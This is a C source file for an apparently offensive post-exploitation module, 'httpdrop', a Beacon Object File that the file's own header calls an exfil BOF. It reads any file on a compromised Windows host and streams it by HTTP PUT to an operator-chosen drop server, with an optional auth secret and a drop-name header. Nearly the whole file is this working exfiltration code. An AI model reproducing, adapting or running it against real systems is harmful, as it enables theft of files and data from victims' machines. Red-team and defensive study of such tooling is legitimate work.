/* httpdrop_windows.c — Windows (COFF) backend for the httpdrop exfil BOF.
 *
 * Reads a target-side file (KERNEL32 CreateFileA/ReadFile into a HeapAlloc buffer)
 * and PUTs it to the drop URL over WinHTTP. TLS is provided by the OS (WinHTTP
 * WINHTTP_FLAG_SECURE) — no linked crypto, no extra externs. Body is streamed with
 * WinHttpWriteData so multi-MB files do not need a doubled buffer.
 *
 * Win32 APIs use the loader's LIB$Func convention (=> __imp_LIB$Func).
 */
#include "bofdefs.h"

typedef void *HINTERNET;
typedef void *HANDLE;
typedef int   BOOL;
typedef unsigned long  DWORD;
typedef unsigned short WORD;
typedef unsigned long long DWORD_PTR;
typedef unsigned short *LPWSTR;
typedef const unsigned short *LPCWSTR;

#define INVALID_HANDLE_VALUE ((HANDLE)(long long)-1)
#define GENERIC_READ         0x80000000u
#define FILE_SHARE_READ      0x00000001u
#define OPEN_EXISTING        3
#define FILE_ATTRIBUTE_NORMAL 0x80

#define WINHTTP_FLAG_SECURE               0x00800000u
#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY 0
#define WINHTTP_QUERY_STATUS_CODE         19
#define WINHTTP_QUERY_FLAG_NUMBER         0x20000000u
#define WINHTTP_ADDREQ_FLAG_ADD           0x20000000u
#define WINHTTP_NO_ADDITIONAL_HEADERS     0
#define WINHTTP_NO_REQUEST_DATA           0

WINBOF_IMPORT HANDLE __stdcall KERNEL32$CreateFileA(const char *name, DWORD access, DWORD share,
        void *sa, DWORD disp, DWORD flags, HANDLE tmpl);
WINBOF_IMPORT BOOL   __stdcall KERNEL32$GetFileSizeEx(HANDLE h, long long *size);
WINBOF_IMPORT BOOL   __stdcall KERNEL32$ReadFile(HANDLE h, void *buf, DWORD n, DWORD *read, void *ov);
WINBOF_IMPORT BOOL   __stdcall KERNEL32$CloseHandle(HANDLE h);
WINBOF_IMPORT HANDLE __stdcall KERNEL32$GetProcessHeap(void);
WINBOF_IMPORT void  *__stdcall KERNEL32$HeapAlloc(HANDLE h, DWORD flags, unsigned long long sz);
WINBOF_IMPORT BOOL   __stdcall KERNEL32$HeapFree(HANDLE h, DWORD flags, void *p);
WINBOF_IMPORT DWORD  __stdcall KERNEL32$GetLastError(void);

WINBOF_IMPORT HINTERNET __stdcall WINHTTP$WinHttpOpen(LPCWSTR agent, DWORD accessType,
        LPCWSTR proxy, LPCWSTR proxyBypass, DWORD flags);
WINBOF_IMPORT HINTERNET __stdcall WINHTTP$WinHttpConnect(HINTERNET session, LPCWSTR server,
        WORD port, DWORD reserved);
WINBOF_IMPORT HINTERNET __stdcall WINHTTP$WinHttpOpenRequest(HINTERNET conn, LPCWSTR verb,
        LPCWSTR object, LPCWSTR version, LPCWSTR referrer, LPCWSTR *accept, DWORD flags);
WINBOF_IMPORT BOOL __stdcall WINHTTP$WinHttpAddRequestHeaders(HINTERNET req, LPCWSTR headers,
        DWORD len, DWORD modifiers);
WINBOF_IMPORT BOOL __stdcall WINHTTP$WinHttpSendRequest(HINTERNET req, LPCWSTR headers, DWORD headersLen,
        void *optional, DWORD optionalLen, DWORD totalLen, DWORD_PTR context);
WINBOF_IMPORT BOOL __stdcall WINHTTP$WinHttpWriteData(HINTERNET req, const void *buf, DWORD n, DWORD *written);
WINBOF_IMPORT BOOL __stdcall WINHTTP$WinHttpReceiveResponse(HINTERNET req, void *reserved);
WINBOF_IMPORT BOOL __stdcall WINHTTP$WinHttpQueryHeaders(HINTERNET req, DWORD infoLevel, LPCWSTR name,
        void *buffer, DWORD *bufLen, DWORD *index);
WINBOF_IMPORT BOOL __stdcall WINHTTP$WinHttpCloseHandle(HINTERNET h);

/* ASCII -> UTF-16LE into wbuf (caller supplies capacity in wchars). */
static void to_wide(const char *s, unsigned short *wbuf, unsigned long cap) {
    unsigned long i = 0;
    for (; s && *s && i + 1 < cap; i++) wbuf[i] = (unsigned short)(unsigned char)s[i];
    wbuf[i] = 0;
}

void go(char *args, int len) {
    datap parser;
    char *url, *secret, *dropname, *file;
    HANDLE heap = KERNEL32$GetProcessHeap();

    BeaconDataParse(&parser, args, len);
    url      = BeaconDataExtract(&parser, 0);
    secret   = BeaconDataExtract(&parser, 0);
    dropname = BeaconDataExtract(&parser, 0);
    file     = BeaconDataExtract(&parser, 0);

    if (!url || !*url)  { BeaconPrintf(CALLBACK_ERROR, "httpdrop: missing drop url"); return; }
    if (!file || !*file){ BeaconPrintf(CALLBACK_ERROR, "httpdrop: missing target file"); return; }
    if (!dropname || !*dropname) dropname = (char *)base_name(file);

    char host[256], path[2048];
    int https = 1, port = 443;
    if (url_parse(url, host, sizeof(host), &https, &port, path, sizeof(path)) != 0) {
        BeaconPrintf(CALLBACK_ERROR, "httpdrop: bad url (need http(s)://host[:port]/path)");
        return;
    }

    /* --- read the file --- */
    HANDLE fh = KERNEL32$CreateFileA(file, GENERIC_READ, FILE_SHARE_READ, 0,
                                     OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, 0);
    if (fh == INVALID_HANDLE_VALUE) {
        BeaconPrintf(CALLBACK_ERROR, "httpdrop: open '%s' failed (err %lu)", file, KERNEL32$GetLastError());
        return;
    }
    long long fsz = 0;
    if (!KERNEL32$GetFileSizeEx(fh, &fsz) || fsz < 0) {
        BeaconPrintf(CALLBACK_ERROR, "httpdrop: stat failed"); KERNEL32$CloseHandle(fh); return;
    }
    unsigned char *data = (unsigned char *)KERNEL32$HeapAlloc(heap, 0, (unsigned long long)fsz + 1);
    if (!data) { BeaconPrintf(CALLBACK_ERROR, "httpdrop: alloc %lld failed", fsz); KERNEL32$CloseHandle(fh); return; }
    unsigned long long off = 0;
    while (off < (unsigned long long)fsz) {
        DWORD got = 0;
        DWORD want = (DWORD)((fsz - (long long)off > 0x100000) ? 0x100000 : (fsz - (long long)off));
        if (!KERNEL32$ReadFile(fh, data + off, want, &got, 0) || got == 0) break;
        off += got;
    }
    KERNEL32$CloseHandle(fh);

    /* --- WinHTTP session/connect/request --- */
    unsigned short whost[256], wpath[2048], wverb[8];
    to_wide(host, whost, 256);
    to_wide(path, wpath, 2048);
    to_wide("PUT", wverb, 8);

    HINTERNET hs = WINHTTP$WinHttpOpen(0, WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, 0, 0, 0);
    if (!hs) { BeaconPrintf(CALLBACK_ERROR, "httpdrop: WinHttpOpen failed"); goto free_data; }
    HINTERNET hc = WINHTTP$WinHttpConnect(hs, whost, (WORD)port, 0);
    if (!hc) { BeaconPrintf(CALLBACK_ERROR, "httpdrop: WinHttpConnect failed"); goto close_session; }
    HINTERNET hr = WINHTTP$WinHttpOpenRequest(hc, wverb, wpath, 0, 0, 0,
                                              https ? WINHTTP_FLAG_SECURE : 0);
    if (!hr) { BeaconPrintf(CALLBACK_ERROR, "httpdrop: WinHttpOpenRequest failed"); goto close_conn; }

    /* headers: Content-Type + optional X-Egress-Auth + X-Drop-Name */
    char hdr[1024];
    char *hp = hdr;
    hp = b_append(hp, "Content-Type: application/octet-stream\r\n");
    if (secret && *secret) {
        hp = b_append(hp, "X-Egress-Auth: ");
        hp = b_append(hp, secret);
        hp = b_append(hp, "\r\n");
    }
    hp = b_append(hp, "X-Drop-Name: ");
    hp = b_append(hp, dropname);
    unsigned short whdr[1024];
    to_wide(hdr, whdr, 1024);

    if (!WINHTTP$WinHttpSendRequest(hr, whdr, (DWORD)-1L, 0, 0, (DWORD)off, 0)) {
        BeaconPrintf(CALLBACK_ERROR, "httpdrop: WinHttpSendRequest failed (err %lu)", KERNEL32$GetLastError());
        goto close_req;
    }
    /* stream the body */
    unsigned long long sent = 0;
    while (sent < off) {
        DWORD written = 0;
        DWORD chunk = (DWORD)((off - sent > 0x100000) ? 0x100000 : (off - sent));
        if (!WINHTTP$WinHttpWriteData(hr, data + sent, chunk, &written) || written == 0) {
            BeaconPrintf(CALLBACK_ERROR, "httpdrop: WinHttpWriteData failed"); goto close_req;
        }
        sent += written;
    }
    if (!WINHTTP$WinHttpReceiveResponse(hr, 0)) {
        BeaconPrintf(CALLBACK_ERROR, "httpdrop: no response (err %lu)", KERNEL32$GetLastError());
        goto close_req;
    }
    DWORD status = 0, slen = sizeof(status), idx = 0;
    WINHTTP$WinHttpQueryHeaders(hr, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                0, &status, &slen, &idx);
    if (status >= 200 && status < 300) {
        BeaconPrintf(CALLBACK_OUTPUT, "httpdrop: PUT %llu bytes -> %s (HTTP %lu, RAW/unsealed)", sent, host, status);
    } else {
        BeaconPrintf(CALLBACK_ERROR, "httpdrop: drop rejected (HTTP %lu)", status);
    }

close_req:
    WINHTTP$WinHttpCloseHandle(hr);
close_conn:
    WINHTTP$WinHttpCloseHandle(hc);
close_session:
    WINHTTP$WinHttpCloseHandle(hs);
free_data:
    /* scrub + free the plaintext buffer (P4 ephemeral) */
    b_memset(data, 0, (unsigned long)off);
    KERNEL32$HeapFree(heap, 0, data);
}
